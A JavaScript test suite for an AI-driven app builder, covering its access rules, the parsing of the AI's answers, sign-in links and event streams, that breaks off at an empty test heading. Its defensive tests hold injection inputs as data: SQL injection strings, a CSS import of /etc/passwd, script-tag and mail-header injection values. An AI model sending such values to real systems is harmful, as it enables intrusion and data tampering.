// Runs the real server, the real pages and a real PostgreSQL. Only the AI and the company's sign-in are stand-ins.
import assert from 'node:assert/strict';
import { execFileSync, spawn } from 'node:child_process';
import { createHash, generateKeyPairSync, randomUUID, sign } from 'node:crypto';
import { createSocket } from 'node:dgram';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, request } from 'node:http';
import { createRequire } from 'node:module';
import { createServer as createTcp } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, describe, test } from 'node:test';
import { setTimeout as sleep } from 'node:timers/promises';
import pg from 'pg';
import tedious from 'tedious';
import { EMPTY, PROMPT, apply, review } from './ai.js';
import { colours, contrast, readable as readableColour, token } from './brand.js';
import { styles } from './tailwind.js';
import { readApp } from './git.js';
import { Refused, allows, checkValue, due, facts, news as messages, problems, readable, samples } from './rules.js';
import { access, open } from './store.js';

const EXAMPLE = PROMPT.slice(PROMPT.lastIndexOf('<note>')); // the app the AI is shown as an example is the one tested here
const EXPENSES = apply(EMPTY, EXAMPLE).app;
const answer = ({ note = 'Done.', model, page, js, checks = { [note]: [['see', 'x']] } }) => [`<note>${note}</note>`, model && `<model>${JSON.stringify(model)}</model>`,
  page && `<page>${page}</page>`, js && `<js>${js}</js>`, `<checks>${JSON.stringify(checks)}</checks>`].filter(Boolean).join('\n');
const withKinds = (model, kinds) => ({ ...model, kinds: { ...model.kinds, ...kinds } });
const listen = server => new Promise(done => server.listen(0, '127.0.0.1', () => done(server.address().port)));

const SERVER = process.env.TEST_DATABASE_URL ?? 'postgres://postgres:test@127.0.0.1:5433/postgres';
const MSSQL = SERVER.startsWith('mssql:');
async function sql(url, text) {
  if (MSSQL) {
    const u = new URL(url), c = new tedious.Connection({ server: u.hostname, authentication: { type: 'default', options: { userName: u.username, password: u.password } }, options: { port: Number(u.port), database: u.pathname.slice(1), trustServerCertificate: true, rowCollectionOnRequestCompletion: true } });
    await new Promise((done, fail) => c.connect(e => (e ? fail(e) : done())));
    try { return await new Promise((done, fail) => c.execSqlBatch(new tedious.Request(text, (e, n, rows) => (e ? fail(e) : done(rows.map(r => Object.fromEntries(r.map(x => [x.metadata.colName, x.value]))))))));
    } finally { c.close(); }
  }
  const c = new pg.Client({ connectionString: url }); await c.connect(); try { return (await c.query(text)).rows; } finally { await c.end(); } }

// ---- A server with its own data. `think` gets what the AI would get and returns what it answers.

async function world(t, think = () => EXAMPLE, more = {}) {
  const asked = [], answered = [], name = `t${randomUUID().replaceAll('-', '')}`, url = Object.assign(new URL(SERVER), { pathname: name }).href;
  await sql(SERVER, `CREATE DATABASE ${name}`);
  const ai = createServer(async (req, res) => {
    const json = (status, value) => res.writeHead(status, { 'content-type': 'application/json' }).end(JSON.stringify(value));
    if (req.url.startsWith('/v1/models')) return json(200, { data: [{ id: 'claude-opus-test', type: 'model' }], has_more: false });
    let body = '';
    for await (const part of req) body += part;
    const text = JSON.parse(body).messages[0].content, part = tag => text.match(new RegExp(`<${tag}>\n([^]*?)\n</${tag}>`))?.[1];
    asked.push(text);
    let said;
    try { said = await think({ text, request: part('request'), problems: part('problems'), previous: part('previous'), taken: part('taken'), wishes: part('wishes'), model: JSON.parse(part('model')) }); } catch (e) { return json(400, { error: { type: 'invalid_request_error', message: e.message } }); }
    answered.push(said);
    res.writeHead(200, { 'content-type': 'text/event-stream' });
    const event = (type, data) => res.write(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
    event('message_start', { message: { id: 'm', type: 'message', role: 'assistant', model: 'claude-opus-test', content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 1, output_tokens: 1 } } });
    event('content_block_start', { index: 0, content_block: { type: 'text', text: '' } });
    event('content_block_delta', { index: 0, delta: { type: 'text_delta', text: said } });
    event('content_block_stop', { index: 0 });
    event('message_delta', { delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 1 } });
    event('message_stop', {});
    res.end();
  });
  const env = { PATH: process.env.PATH, DATABASE_URL: url, PORT: 0, ANTHROPIC_API_KEY: 'test', ANTHROPIC_BASE_URL: `http://127.0.0.1:${await listen(ai)}`, ...more };
  const w = { asked, log: '', sql: text => sql(url, text), env };
  w.start = async () => {
    const from = w.log.length;
    w.server = spawn(process.execPath, ['--disable-warning=ExperimentalWarning', 'server.js'], { cwd: import.meta.dirname, env });
    for (const out of [w.server.stdout, w.server.stderr]) out.on('data', d => { w.log += d; });
    while (!/Running at \S+\n/.test(w.log.slice(from)) || !(env.OIDC_ISSUER || /#join=\S+\n/.test(w.log))) { assert.equal(w.server.exitCode, null, w.log); await sleep(10); }
    w.url = w.log.slice(from).match(/Running at ([^\s"]+)/)[1];
  };
  w.stop = (signal = 'SIGKILL') => new Promise(done => { if (w.server.exitCode !== null || w.server.signalCode) return done(w.server.exitCode); w.server.once('exit', done); w.server.kill(signal); });
  t.after(async () => {
    if (w.server.exitCode) t.diagnostic(w.log); // it stopped by itself, and this says why
    await w.stop(); ai.close(); ai.closeAllConnections();
    const [users, records, versions] = await Promise.all(['SELECT id, name FROM app_user', 'SELECT id, data FROM app_record', 'SELECT request FROM app_version'].map(w.sql));
    // Whatever a test was about: of all that is stored, the AI was sent only what it had said itself or what someone wrote in a wish.
    const stored = [...users.flatMap(u => [u.id, u.name]), ...records.flatMap(r => [r.id, ...Object.values(JSON.parse(r.data)).flat()])];
    const open = [...answered, ...versions.map(v => v.request)].join('\n');
    const leaked = stored.filter(v => typeof v === 'string' && !open.includes(v) && asked.some(a => a.includes(v)));
    await sql(SERVER, MSSQL ? `ALTER DATABASE ${name} SET SINGLE_USER WITH ROLLBACK IMMEDIATE; DROP DATABASE ${name}` : `DROP DATABASE ${name} WITH (FORCE)`);
    assert.deepEqual(leaked, [], 'the AI was sent production data');
  });
  await w.start();

  w.post = (fn, sent, headers) => fetch(`${w.url}/${fn}`, { method: 'POST', headers: { 'sec-fetch-site': 'same-origin', ...headers }, body: JSON.stringify(sent ?? {}) });
  w.signIn = async link => w.as((await w.post('join', { token: link })).headers.get('set-cookie').split(';')[0]);
  w.as = cookie => {
    const call = async (fn, sent) => { const res = await w.post(fn, sent, { cookie }), got = await res.json(); if (!res.ok) throw Object.assign(new Error(got.error), { status: res.status }); return got; };
    // Plays the browser that tries a version before its author gets it. `failures` is what it reports.
    const settled = async (failures = () => []) => {
      for (const end = Date.now() + 8000; Date.now() < end; await sleep(15)) {
        const state = await call('state');
        if (!state.job && !state.queued) return state;
        if (state.job?.state === 'checking') await call('checked', { id: state.job.id, draft: state.job.draft, failures: failures(state.job) });
      }
      throw new Error('still not done');
    };
    return { call, cookie, settled, ask: async (request, failures) => { await call('ask', { request }); return settled(failures); },
      rows: async (kind, on) => (await call('list', { kind, on })).rows, save: (kind, record, on) => call('save', { kind, record, on }) };
  };
  w.link = async name => { const { user, link } = await w.owner.call('invite', { name }); return { id: user, url: `${w.url}/#join=${link}`, link }; };
  w.person = async name => { const { id, link } = await w.link(name); return { id, ...await w.signIn(link) }; };
  if (!env.OIDC_ISSUER) w.owner = await w.signIn(w.log.match(/#join=([\w-]+)/)[1]);
  w.share = async (who = w.owner) => w.owner.call('share', { version: (await who.call('state')).version });
  return w;
}

// ---- The access rules by themselves

describe('rules', () => {
  const people = ['anna', 'bob', 'mia', 'max'].map(id => ({ id, roles: id[0] === 'm' ? ['manager'] : [] }));
  const everyone = (db, ...models) => Object.fromEntries(people.map(me => [me.id, access({ db, models, people, me })]));

  test('decide whatever is sent', () => {
    const { anna, bob, mia, max } = everyone(open(), EXPENSES.model), taxi = { title: 'Taxi', amount: 12, status: 'sent' };
    const { id, rev, by } = anna.save('expense', { ...taxi, by: 'bob', at: '2000-01-01' });
    assert.equal(by, 'anna', 'nobody can add something in the name of someone else');
    for (const wrong of [{ status: 'approved' }, { amount: -1 }, { amount: '12' }, { amount: null }, { title: '' }, { title: 'x'.repeat(201) }, { paid: true }, { status: 'x' }]) assert.throws(() => anna.save('expense', { ...taxi, ...wrong }));
    assert.deepEqual([anna, bob, mia].map(p => p.list('expense').rows.length), [1, 0, 1]);
    assert.throws(() => bob.save('expense', { id, title: 'Mine' }), /not there/, 'what you cannot see does not exist');
    assert.throws(() => bob.remove('expense', id), /not there/);
    assert.throws(() => anna.save('expense', { id, rev, status: 'approved' }), /not allowed/);
    assert.throws(() => mia.save('expense', { id, rev, status: 'approved', amount: 999 }), /not allowed/, 'only the status may change');
    const own = mia.save('expense', { ...taxi, title: 'Hotel' });
    assert.throws(() => mia.save('expense', { id: own.id, rev: own.rev, status: 'approved' }), /not allowed/, 'not even managers approve their own');
    mia.save('expense', { id, rev, status: 'approved' });
    assert.throws(() => max.save('expense', { id, rev, status: 'rejected' }), /Someone else changed this/);
    assert.throws(() => max.save('expense', { id, status: 'rejected' }), /not allowed/, 'it has been decided already');
    assert.throws(() => anna.remove('expense', id), /not allowed/);
  });

  test('follow references, in the record as it was and as it becomes', () => {
    const model = { name: 'Work', lang: 'en', roles: ['manager'], kinds: {
      project: { fields: { name: { type: 'text' }, members: { type: 'people' } }, read: [{ who: 'members' }], create: [{ who: 'role:manager' }], unique: [['name']] },
      task: { fields: { title: { type: 'text' }, project: { type: 'ref', to: 'project', required: true }, doer: { type: 'person' }, due: { type: 'date' } },
        read: [{ who: 'project.members' }], create: [{ who: 'project.members', to: { doer: [null, 'me'] } }], update: [{ who: 'project.members' }] } } };
    assert.deepEqual(problems(model), []);
    const { anna, bob, mia } = everyone(open(), model);
    const [a, b] = [['A', ['anna', 'mia']], ['B', ['bob', 'mia']]].map(([name, members]) => mia.save('project', { name, members }));
    assert.throws(() => mia.save('project', { name: 'A', members: ['mia'] }), /already is one with the same name/);
    const task = anna.save('task', { title: 'x', project: a.id, doer: 'anna', due: '2027-02-28' });
    assert.throws(() => anna.save('task', { title: 'x', project: a.id, doer: 'bob' }), /not allowed/);
    assert.throws(() => anna.save('task', { title: 'x', project: b.id }), /must be a project you can see/);
    assert.throws(() => anna.save('task', { id: task.id, project: b.id }), /must be a project you can see/);
    assert.throws(() => anna.save('task', { id: task.id, due: '2027-02-31' }), /must be a day/);
    assert.equal(bob.list('task').rows.length, 0);
    assert.equal(mia.save('task', { id: task.id, project: b.id }).project, b.id, 'someone in both can move it');
    assert.equal(bob.list('task').rows.length, 1);
  });

  test('let two versions share records, because a save keeps what its version does not know', () => {
    const db = open(), newer = withKinds(EXPENSES.model, { expense: { ...EXPENSES.model.kinds.expense, fields: { ...EXPENSES.model.kinds.expense.fields, project: { type: 'text' } } } });
    const { anna } = everyone(db, newer, EXPENSES.model), { mia } = everyone(db, EXPENSES.model);
    const { id, rev } = anna.save('expense', { title: 'Taxi', amount: 12, status: 'sent', project: 'X' });
    assert.equal('project' in mia.save('expense', { id, rev, status: 'approved' }), false);
    assert.deepEqual(anna.list('expense').rows.map(x => [x.status, x.project]), [['approved', 'X']]);
  });

  test('with any mistake in them are refused, because a misspelt condition could open access', () => {
    assert.deepEqual(problems(EXPENSES.model), []);
    const spoil = change => { const model = structuredClone(EXPENSES.model); change(model.kinds.expense, model); return problems(model).length; };
    for (const change of [e => { e.read[0].wen = {}; }, e => { e.read[0].who = 'role:boss'; }, e => { e.read[0].who = 'title'; }, e => { e.read.push({}); }, e => { e.raed = []; }, e => { e.read = {}; }, e => { e.update[0].when = { staus: ['sent'] }; },
      e => { e.update[0].when = { status: ['snet'] }; }, e => { e.update[0].when = { status: [] }; }, e => { e.update[0].set = []; }, e => { e.update[0].not = null; }, e => { e.create[0].when = { status: ['sent'] }; }, e => { e.fields.id = { type: 'text' }; },
      e => { e.fields.x = { type: 'file' }; }, e => { e.fields.x = { type: 'ref', to: 'y' }; }, e => { e.fields.constructor = { type: 'text' }; }, e => { e.unique = [['x']]; }, (e, m) => { m.roles.push('owner'); }, (e, m) => { m.lang = '"><script>'; }])
      assert.ok(spoil(change) > 0, String(change));
  });

  test('keep bookings from overlapping, whoever can see them', () => {
    const fields = { car: { type: 'text' }, start: { type: 'time' }, end: { type: 'time' }, state: { type: 'choice', of: ['booked', 'cancelled'] } };
    const model = { name: 'Cars', lang: 'en', roles: [], kinds: { trip: { fields, read: [{ who: 'by' }], create: [{ who: 'everyone' }], update: [{ who: 'by' }], noOverlap: [{ from: 'start', to: 'end', same: ['car'], when: { state: ['booked'] } }] } } };
    assert.deepEqual(problems(model), []);
    assert.ok(facts(model).includes('trip: no two with the same car can overlap between start and end, when state is “booked”.'));
    const at = h => `2027-03-01T${h}:00:00.000Z`, { anna, bob } = everyone(open(), model), trip = (start, end, more) => ({ car: 'Volvo', start: at(start), end: at(end), state: 'booked', ...more });
    const first = anna.save('trip', trip('10', '12')), no = (who, r) => assert.throws(() => who.save('trip', r), /^Error: This overlaps with another one that has the same car\.$/);
    for (const [a, b] of [['09', '11'], ['11', '13'], ['09', '13'], ['10', '12'], ['11', '12']]) no(bob, trip(a, b));
    bob.save('trip', trip('12', '13')); bob.save('trip', trip('08', '10')); bob.save('trip', trip('10', '12', { car: 'Fiat' }));
    const spare = bob.save('trip', trip('10', '12', { state: 'cancelled' }));
    no(bob, { ...spare, state: 'booked' });
    anna.save('trip', { ...first, state: 'cancelled' });
    bob.save('trip', { ...spare, state: 'booked' });
    for (const end of ['14', '13']) assert.throws(() => bob.save('trip', trip('14', end)), /must be after/);
    const days = { ...model, kinds: { trip: { ...model.kinds.trip, fields: { start: { type: 'date' }, end: { type: 'date' } }, noOverlap: [{ from: 'start', to: 'end' }] } } }, { anna: a } = everyone(open(), days);
    a.save('trip', { start: '2027-03-01', end: '2027-03-01' });
    assert.throws(() => a.save('trip', { start: '2027-03-01', end: '2027-03-02' }), /overlaps/);
    a.save('trip', { start: '2027-03-02', end: '2027-03-02' });
    for (const o of [{}, { from: 'start', to: 'car' }, { from: 'start', to: 'start' }, { from: 'start', to: 'end', same: ['x'] }, { from: 'start', to: 'end', when: { state: ['x'] } }, { from: 'start', to: 'end', whn: {} }, null])
      assert.ok(problems({ ...model, kinds: { trip: { ...model.kinds.trip, noOverlap: [o] } } }).length, JSON.stringify(o));
  });

  test('read as sentences', () => assert.deepEqual(facts(EXPENSES.model), [
    'expense keeps title (text up to 200 characters), amount (a number from 0) and status (sent, approved or rejected).',
    'expense: the person who added it can see it.',
    'expense: anyone with the role manager can see it.',
    'expense: everyone can add it, with status “sent”.',
    'expense: anyone with the role manager can change status, when status is “sent”, setting status to “approved” or “rejected”, but not the person who added it.',
    'expense: the person who added it can delete it, when status is “sent”.']));

  test('make every accent colour readable, in light and in dark', () => {
    for (const colour of ['#ffff00', '#000000', '#ffffff', '#00ff00', '#ff0000', '#0000ff', '#7f7f7f', '#4338ca', '#e8590c', ...Array.from({ length: 200 }, (_, i) => `#${(i * 83886).toString(16).padStart(6, '0')}`)]) for (const dark of [false, true]) {
      const [key, on] = readableColour(colour, dark);
      for (const [a, b] of [[key, token('back', dark)], [key, token('panel', dark)], [key, token('soft', dark)], [on, key]]) assert.ok(contrast(a, b) >= 4.5, `${colour} became ${key}: ${a} on ${b}`);
    }
    assert.equal(readableColour('#4338ca', false)[0], '#4338ca', 'one that is fine stays as it is');
    for (const bad of ['red', '#fff', '#12345g', '}body{display:none', null]) assert.equal(colours(bad), '');
  });

  test('say who gets which message, and when', () => {
    const fields = { title: { type: 'text' }, state: { type: 'choice', of: ['open', 'done'] }, due: { type: 'date' }, who: { type: 'person' } };
    const model = notify => ({ name: 'Tasks', lang: 'en', roles: ['boss'], kinds: { task: { fields, read: [{ who: 'everyone' }], notify } } });
    const good = [{ who: 'role:boss', on: 'create', to: { state: ['open'] }, text: 'A new task' }, { who: 'who', not: 'by', on: 'update', when: { state: ['open'] }, to: { state: ['done'] }, text: 'It is done' }, { who: 'who', before: 'due', days: 1, when: { state: ['open', null] }, text: 'Due tomorrow' }];
    assert.deepEqual(problems(model(good)), []);
    assert.deepEqual(facts(model(good)).slice(2), ['task: anyone with the role boss gets the message “A new task” when one is added, with state “open”.',
      'task: whoever is in “who”, but not the person who added it, gets the message “It is done” when one is changed, when state is “open”, setting state to “done”.', 'task: whoever is in “who” gets the message “Due tomorrow” 1 day before due, when state is “open” or empty.']);
    for (const bad of [{}, null, { who: 'x', on: 'create', text: 'Hello' }, { who: 'who', on: 'delete', text: 'Hello' }, { who: 'who', on: 'update', text: 'Hello' }, { who: 'who', on: 'create', text: 'a\nBcc: x' }, { who: 'who', on: 'create', text: 'x'.repeat(121) },
      { who: 'who', on: 'create', when: { state: ['open'] }, text: 'Hello' }, { who: 'who', before: 'title', days: 1, text: 'Hello' }, { who: 'who', before: 'due', days: 0.5, text: 'Hello' }, { who: 'who', before: 'due', days: 1, on: 'create', text: 'Hello' }, { who: 'who', on: 'create', to: { state: ['x'] }, text: 'Hello' }])
      assert.ok(problems(model([bad])).length, JSON.stringify(bad));
    const told = { ...EXPENSES, model: withKinds(EXPENSES.model, { expense: { ...EXPENSES.model.kinds.expense, notify: [{ who: 'by', on: 'create', text: 'Hello' }] } }) };
    assert.deepEqual(review(told, EXPENSES, [], []), [], 'which needs no check in the browser');
    const def = model(good).kinds.task, texts = (old, next) => messages(def, old, next).map(n => n.text);
    assert.deepEqual([texts(null, { state: 'open' }), texts(null, { state: 'done' }), texts({ state: 'open' }, { state: 'done' }), texts({ state: 'done' }, { state: 'done' }), texts({ state: 'open' }, { state: 'open' })], [['A new task'], [], ['It is done'], [], []]);
    const at = s => due(def, { id: 'a', state: 'open', due: '2027-03-10' }, new Date(s)).length;
    assert.deepEqual(['2027-03-09T07:59:00', '2027-03-09T08:00:00', '2027-03-10T07:59:00', '2027-03-10T08:01:00'].map(at), [0, 1, 1, 0]);
  });

  test('allow exactly the same when the database decides', () => {
    let seed = 7, shown = 0, all = 0;
    const n = max => (seed = (seed * 48271) % 2147483647) % max, pick = a => a[n(a.length)], some = (a, max) => Array.from({ length: 1 + n(max) }, () => pick(a));
    const ids = ['anna', 'bob', 'mia', `o'x"\\`], STATES = ['open', `it's "so"`, 'ä\\n'], value = { state: STATES, size: [0, 1, -2.5, 1e21], done: [true, false], who: [...ids, 'me'], day: ['2027-01-01', '2026-02-03'] };
    const fields = to => ({ title: { type: 'text' }, state: { type: 'choice', of: STATES }, size: { type: 'number' }, done: { type: 'bool' }, who: { type: 'person' }, team: { type: 'people' }, day: { type: 'date' }, up: { type: 'ref', to } });
    const who = () => pick(['everyone', 'role:boss', 'by', 'who', 'team', 'up.by', 'up.who', 'up.team', 'up.up.by', 'up.up.team']);
    const cond = () => Object.fromEntries(some(Object.keys(value), 2).map(f => [f, some([...value[f], null], 2)]));
    const rule = () => ({ who: who(), ...(n(3) ? {} : { not: who() }), ...(n(2) ? { when: cond() } : {}), ...(n(5) ? {} : { to: cond() }) });
    for (let round = 0; round < 60; round++) {
      const model = () => ({ name: 'x', lang: 'en', roles: ['boss'], kinds: { a: { fields: fields('b'), read: some([0], 3).map(rule) }, b: { fields: fields('a'), read: some([0], 3).map(rule) } } });
      const models = [model(), ...(n(2) ? [model()] : [])];
      const rows = Array.from({ length: 60 }, (_, i) => { const kind = i % 2 ? 'a' : 'b', data = {};
        for (const f of Object.keys(value)) if (n(4)) data[f] = pick([...value[f].filter(v => v !== 'me'), null]);
        if (n(4)) data.team = pick([null, [], some(ids, 3)]); if (n(4)) data.up = pick([`r${n(62)}`, null]); data.title = pick(['Ärla', 'taxi home', '100%_']);
        return { id: `r${i}`, kind, by: pick(ids), at: new Date(1.8e12 + i * 1e6).toISOString(), rev: 1, data: JSON.stringify(data) }; });
      const db = open(rows), load = id => { const r = rows.find(x => x.id === id); return r && { ...JSON.parse(r.data), id: r.id, by: r.by }; };
      for (const kind of ['a', 'b']) for (const id of ids) for (const roles of [[], ['boss']]) for (const { kinds } of models) {
        const me = { id, roles }, [sql, put] = readable(kinds[kind], me), got = db.prepare(`SELECT id FROM record r WHERE kind='${kind}' AND ${sql}`).all(...put).map(r => r.id);
        assert.deepEqual(got, rows.filter(r => r.kind === kind).map(r => load(r.id)).filter(r => allows(kinds[kind], 'read', me, r, r, load)).map(r => r.id), JSON.stringify(kinds[kind].read));
        shown += got.length; all += 30;
      }
      const me = { id: 'anna', roles: [] }, data = access({ db, models, me, people: [] }), whole = data.list('a').rows, ask = a => data.list('a', a), ordered = a => ask(a).rows.map(r => r.id);
      assert.deepEqual(ordered({}), whole.map(r => r.id));
      const where = cond(), fits = r => Object.entries(where).every(([f, vs]) => vs.some(v => (v === 'me' ? 'anna' : v) === r[f])), fit = whole.filter(fits);
      assert.deepEqual(ordered({ where }), fit.map(r => r.id));
      assert.deepEqual(ordered({ where, sort: '-at', limit: 2, skip: 1 }), fit.map(r => r.id).reverse().slice(1, 3));
      const { rows: none, count, sum } = ask({ where: { size: { from: -3, to: 1 } }, limit: 0, sum: 'size' }), sized = whole.filter(r => r.size !== null && r.size <= 1);
      assert.deepEqual([none, count, sum.size], [[], sized.length, sized.reduce((s, r) => s + r.size, 0)]);
      assert.deepEqual(ordered({ search: 'HOME Ta' }), whole.filter(r => r.title === 'taxi home').map(r => r.id));
      assert.deepEqual(ordered({ search: 'ärl' }), whole.filter(r => r.title === 'Ärla').map(r => r.id));
      assert.deepEqual(ordered({ where: { team: 'me' } }), whole.filter(r => r.team.includes('anna')).map(r => r.id));
      assert.deepEqual(ordered({ where: { id: ['r1', 'r3'], by: ids, at: { from: '2027-01-01' } } }), whole.filter(r => ['r1', 'r3'].includes(r.id)).map(r => r.id));
      db.close();
    }
    assert.ok(shown > all * 0.1 && shown < all * 0.9, 'both answers come up often');
    const data = access({ db: open(), models: [EXPENSES.model], me: people[0], people });
    for (const bad of [{ where: { secret: 1 } }, { where: { "title' OR 1=1 --": 1 } }, { where: { toString: 1 } }, { where: [] }, { where: 'x' }, { where: { title: { from: 'a' } } }, { where: { amount: { from: '1' } } }, { where: { amount: { like: 1 } } }, { where: { title: [[1]] } },
      { where: { at: { from: 'x' } } }, { sort: 'x' }, { sort: 'at; DROP TABLE record' }, { sort: 'by' }, { limit: -1 }, { limit: 1.5 }, { limit: '1' }, { skip: -1 }, { sum: 'title' }, { sum: ['x'] }]) assert.throws(() => data.list('expense', bad), Refused, JSON.stringify(bad));
  });

  test('make up records of every shape people could have saved', () => {
    const fields = { shop: { type: 'ref', to: 'shop', required: true }, mood: { type: 'choice', of: ['good', 'bad'], required: true }, day: { type: 'date' }, left: { type: 'time' }, paid: { type: 'bool' },
      sum: { type: 'number', min: 1, max: 9 }, high: { type: 'number', min: 5e6 }, low: { type: 'number', max: -5e6 }, crew: { type: 'people', required: true }, earlier: { type: 'ref', to: 'visit' }, with: { type: 'person' }, team: { type: 'people' }, why: { type: 'text', max: 90 }, added: { type: 'text', required: true } }, { added, ...before } = fields;
    const model = visit => ({ kinds: { shop: { fields: { name: { type: 'text', required: true } }, delete: [{ who: 'everyone' }] }, visit: { fields: visit } } }), people = ['member', 'gone'].map(id => ({ id }));
    const rows = samples(model(fields), [model({ ...before, mood: { ...before.mood, of: ['awful'] } })], people).map(r => ({ ...r, ...JSON.parse(r.data) })), visits = rows.filter(r => r.kind === 'visit');
    const find = { person: id => people.some(p => p.id === id), record: (kind, id) => id === 'deleted' || rows.some(r => r.kind === kind && r.id === id) };
    const def = { fields: { ...fields, mood: { ...fields.mood, of: ['good', 'bad', 'awful'] } } };
    for (const v of visits) for (const f in fields) if (v[f] !== null) checkValue(def, f, v[f], find);
    for (const f in fields) assert.deepEqual([visits.some(v => v[f] === null), visits.some(v => v[f] !== null)], [!['shop', 'mood', 'crew'].includes(f), true], f);
    for (let v of visits) for (let steps = 0; (v = visits.find(x => x.id === v.earlier)); steps++) assert.ok(steps < visits.length, 'records do not refer to each other in a circle');
    assert.deepEqual(new Set(visits.map(v => v.mood)), new Set(['good', 'bad', 'awful']), 'choices that existed before are still in old records');
    assert.equal(samples({ kinds: { a: { fields: { b: { type: 'choice', of: Array.from({ length: 1e5 }, (_, i) => `c${i}`) } } } } }, [], people).length, 20);
    assert.ok(visits.some(v => v.shop === 'deleted') && visits.some(v => v.by === 'gone') && visits.some(v => v.why?.length === 90));
  });
});

describe('the answer of the AI', () => {
  test('gets styles for its Tailwind classes, whatever else is in it', async () => {
    const css = await styles(`<p class="p-4 [&>b]:mt-1 before:content-['x']">const c = big ? 'text-red-700' : 'grid-cols-[1fr_auto]'`);
    for (const rule of ['.p-4 {', ':mt-1 > b {', "--tw-content: 'x'", '.text-red-700 {', '1fr auto', '@layer base', 'margin: auto']) assert.ok(css.includes(rule), rule);
    const from = Date.now();
    for (const odd of ['constructor __proto__ toString', '@plugin "fs"; @import "/etc/passwd"; @source inline("p-{1..300000}");', '['.repeat(1e5), 'hover:'.repeat(1e5) + 'p-4', 'p-[' + '('.repeat(1e5), 'p-1/'.repeat(1e5), "'".repeat(1e5)]) assert.ok((await styles(odd)).length < 1e5, odd.slice(0, 20));
    assert.ok(Date.now() - from < 3000, `${Date.now() - from} ms`);
    const plain = { ...EXPENSES, page: '<h1>Hi</h1>' };
    assert.match(review(plain, EXPENSES, [], []).join(), /must begin with <body class/);
    assert.doesNotMatch(review(plain, { ...plain, js: '' }, [], []).join(), /body class/); // made before Tailwind was here
  });
  test('is applied only when it is clear', () => {
    assert.deepEqual(review(EXPENSES, EMPTY, [], []), []);
    const edit = (old, now) => apply(EXPENSES, `<note>x</note><edit part="js"><old>${old}</old><new>${now}</new></edit>`);
    assert.match(edit(`'Approve')`, `'Accept $&')`).app.js, /'Accept \$&'\)/);
    for (const broken of [edit('not there', ''), edit('app', 'x'), edit('', 'x'), apply(EXPENSES, '<js>half'), apply(EXPENSES, '<model>{"name"</model>'), apply(EXPENSES, '<edit part="model"><old>a</old><new>b</new></edit>')]) {
      assert.equal(broken.bad.length, 1);
      assert.deepEqual(broken.app, EXPENSES);
    }
    assert.equal(apply(EXPENSES, '<note>Which currency?</note>').changed, false);
    assert.match(review({ ...EXPENSES, js: 'other' }, EXPENSES, [], [])[0], /add or change a check/);
  });

  test('cannot give a name a new meaning, not even one that nobody has any more', () => {
    const { amount, ...others } = EXPENSES.model.kinds.expense.fields, having = fields => ({ ...EXPENSES, model: withKinds(EXPENSES.model, { expense: { ...EXPENSES.model.kinds.expense, fields } }) });
    const without = having(others), before = [EXPENSES.model, without.model], about = type => review(having({ ...others, amount: { type } }), without, before, []).filter(b => b.startsWith('model:'));
    assert.deepEqual([about('text'), about('number')], [['model: expense.amount has been number before and cannot become text, choose another name'], []]);
  });

  test('cannot keep the server busy, however odd it is', () => {
    const from = performance.now();
    for (const s of ['<note>', '<js><page>', '<edit part="js">', '<edit part="js"><old>', '<edit part="js"><old>a</old><new></new></edit>', '\n', '<a ']) for (const end of ['', '</note>', '</js>']) review(apply(EXPENSES, s.repeat(3e5 / s.length) + end).app, EXPENSES, [], []);
    assert.ok(performance.now() - from < 3000, `${Math.round(performance.now() - from)} ms`);
  });
});

// ---- The server, as someone without a browser would attack it

describe('the server', { concurrency: 4 }, () => {
  test('lets people in by a link that works once, and only from its own page', async t => {
    const w = await world(t), { id, link } = await w.link('Anna');
    for (const site of ['cross-site', 'same-site', 'none', '']) assert.equal((await w.post('join', { token: link }, { 'sec-fetch-site': site })).status, 403);
    assert.deepEqual(await (await w.post('join', { token: link, look: true })).json(), { name: 'Anna' });
    const headers = await new Promise((done, fail) => request(`${w.url}/join`, { method: 'POST', headers: { host: 'app.example', 'sec-fetch-site': 'same-origin' } }, res => done(res.headers)).on('error', fail).end(JSON.stringify({ token: link })));
    assert.match(headers['set-cookie'][0], /^__Host-s=[\w-]{43}; Path=\/; HttpOnly; SameSite=Strict; Max-Age=\d+; Secure$/);
    assert.equal((await w.post('join', { token: link })).status, 400, 'used already');
    assert.equal((await w.post('state')).status, 401);
    assert.equal((await fetch(`${w.url}/app/1`)).status, 404);
    for (const [path, sent] of [['state', null], ['list', { kind: {}, on: 5 }], ['copy', { version: {} }], ['checked', { id: [] }], ['save', { kind: 'constructor', record: 'x' }]]) assert.notEqual((await w.post(path, sent, { cookie: w.owner.cookie })).status, 500, path);
    const anna = await w.person('Anna');
    await w.owner.call('signout', { user: anna.id });
    await assert.rejects(anna.call('state'), { status: 401 });
    await w.owner.call('dismiss', { user: id });
    await assert.rejects(w.owner.call('link', { user: id }), /no such person/);
  });

  test('tells open pages what has changed, and only as long as they are signed in', async t => {
    const w = await world(t), anna = await w.person('Anna'), bob = await w.person('Bob');
    const listen = async who => { const res = await fetch(`${w.url}/events`, { headers: { cookie: who.cookie } }), it = { heard: [], ended: false }; (async () => { for await (const part of res.body.pipeThrough(new TextDecoderStream())) it.heard.push(...[...part.matchAll(/event: (\w+)/g)].map(m => m[1])); it.ended = true; })().catch(() => { it.ended = true; }); return it; };
    assert.equal((await fetch(`${w.url}/events`)).status, 404, 'not for strangers');
    const a = await listen(anna), b = await listen(bob), o = await listen(w.owner), next = async act => { for (const x of [a, b, o]) x.heard.length = 0; await act(); await sleep(200); return [a, b, o].map(x => [...new Set(x.heard)].join()); };
    await sleep(200);
    assert.deepEqual(await next(() => anna.ask('expenses')), ['state', '', 'state'], 'a wish concerns its author and the owners');
    assert.deepEqual(await next(() => w.share(anna)), ['state', 'state', 'state']);
    assert.deepEqual(await next(() => bob.save('expense', { title: 'x', amount: 1, status: 'sent' })), ['tick', 'tick', 'tick']);
    assert.deepEqual(await next(() => bob.rows('expense')), ['', '', ''], 'looking changes nothing');
    await w.owner.call('dismiss', { user: bob.id });
    await until(() => b.ended, 'removed, so it ends');
    await anna.call('leave');
    await until(() => a.ended, 'signed out, so it ends');
    assert.equal(o.ended, false);
    assert.equal(await w.stop('SIGTERM'), 0, 'open connections do not keep it from stopping');
  });

  test('sends its security headers with every answer, and lets no other site in', async t => {
